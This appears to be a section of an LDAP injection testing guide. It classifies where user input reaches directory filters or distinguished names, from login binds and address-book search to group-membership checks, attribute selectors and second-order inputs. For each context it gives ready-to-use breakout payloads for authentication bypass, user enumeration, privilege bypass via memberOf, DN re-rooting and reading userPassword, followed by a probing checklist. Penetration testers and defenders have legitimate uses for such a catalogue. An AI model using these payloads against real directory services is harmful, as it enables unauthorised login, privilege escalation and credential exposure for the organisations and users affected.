# Injection Points & Contexts

Where user input reaches the filter/DN string, what the surrounding query looks like, and
the breakout shape for each. Classify the context *before* firing payloads — the breakout
for a value inside `(uid=‹HERE›)` differs from one inside `(&(uid=x)(cn=‹HERE›))` or a DN.

Legend: `‹HERE›` is your injection point. The goal of every breakout is to **close the
clause you sit in, add your logic, and leave the parentheses balanced** so the trailing
`)` the app appends still parses.

---

## 1. Login / bind filter (highest value → auth bypass)

**Server code shape** (search-then-bind):
```
filter = "(&(uid=" + user + ")(userPassword=" + pass + "))"
```
Your `user` sits inside `(uid=‹HERE›)`, AND-ed with a password clause.

**Breakout logic.** You want to neutralise the `userPassword` clause so the password no
longer matters. Close `uid`, re-open an always-true structure, comment-out/ignore the
rest with a NUL or a dangling OR:

```
user = *)(uid=*))(|(uid=*          → (&(uid=*)(uid=*))(|(uid=*)(userPassword=‹pass›))
user = admin)(&)                   → (&(uid=admin)(&))(userPassword=‹pass›))   (⚑ needs the right paren count)
user = admin)(!(&(1=0             → (&(uid=admin)(!(&(1=0)(userPassword=‹pass›))))
```

⚑ The right payload depends on **how many parens the app appends** after your input and
whether `user` and `pass` are in the same filter. Build it by matching the template, not
by guessing. Full set in `03` §C.

## 2. User / people / address-book search (→ enumeration)

**Server code shape:**
```
filter = "(cn=" + q + ")"            or    "(|(cn=" + q + ")(mail=" + q + "))"
```
Input inside `(cn=‹HERE›)`.

**Breakouts:**
```
q = *                              → (cn=*)                       list everything with a cn
q = *)(objectClass=*               → (cn=*)(objectClass=*         widen + probe (balance parens)
q = a*                             → (cn=a*)                      narrow — the blind-extraction primitive
q = *)(|(cn=*                      → (cn=*)(|(cn=*                inject an OR branch
```
If results render, you're **in-band** (dump attributes, `04`). If only a count/empty-vs-nonempty
differs, you're **blind** (`05`).

## 3. Group-membership / authorization check (→ privilege bypass)

**Server code shape:**
```
filter = "(&(uid=" + user + ")(memberOf=cn=admins,ou=groups,dc=x))"
```
App grants access only if the entry matches. Inject to make the membership clause moot:

```
user = admin)(memberOf=*            → match any group the user is in (balance parens)
user = *)(|(memberOf=cn=admins,ou=groups,dc=x    → OR in the privileged group
user = admin)(!(memberOf=cn=blocked,...          → negate a *deny* list clause
```
On **AD**, chain nested groups with the matching-rule-in-chain OID (`03` §G).

## 4. Distinguished-Name (DN) injection

**Server code shape** (DN built for bind or search base):
```
dn = "uid=" + user + ",ou=people,dc=example,dc=com"
```
Here `*` is literal; the live metacharacters are `,` `+` `=` and backslash (RFC 4514).

**Breakouts:**
```
user = admin,ou=admins             → uid=admin,ou=admins,ou=people,...   re-root the RDN path
user = x+uid=admin                 → multi-valued RDN (uid=x + uid=admin)
user = admin\2cou=admins           → smuggle a comma via hex escape if naive-decoded
```
⚑ DN injection usually **re-points which entry you bind/search as**, not boolean logic.
It's narrower than filter injection but can select a privileged DN or a different subtree.
Details and caveats in `03` §F.

## 5. Attribute-selection / requested-attributes injection

Some apps let the client influence *which attributes* are returned
(`?fields=cn,mail` → LDAP "attributes" list) or which attribute is filtered on
(`?searchby=‹attr›`). Inject an attribute name to read secrets the UI never meant to show:

```
searchby = userPassword            → (userPassword=‹q›)       filter on a secret attr
fields   = userPassword,memberOf   → returned attribute list widened
```
This is adjacent to filter injection and often overlooked — test every param that looks
like a field/column/attribute selector.

## 6. Second-order & non-obvious surfaces

- **Stored then queried.** A value saved at registration (display name, email) that later
  lands unescaped in an admin directory search → second-order LDAP injection. Plant a
  wildcard-laden value, then watch an internal tool over-match.
- **Headers / SSO identity.** `X-Forwarded-User`, `REMOTE_USER`, or a SAML/OIDC
  `NameID` mapped straight into `(uid=‹HERE›)`.
- **Password-reset "find account".** `mail` filter — often anonymous and verbose.
- **JSON / GraphQL params** that feed a directory microservice.

---

## Context-classification checklist

1. Send `*`. More rows? → filter, substring context. No change? keep probing.
2. Send `(` then `)`. Error/500 on an unbalanced paren → **parens reach the filter**
   (filter injection confirmed).
3. Send `,` and `+`. Breakage *only* on these, not on `*`/`(` → likely **DN context**.
4. Does anything render? → in-band (`04`). Only yes/no or latency? → blind (`05`).
5. Note which of `* ( ) \ , + =` survived un-escaped — that dictates the catalog entry
   you reach for in `03`.
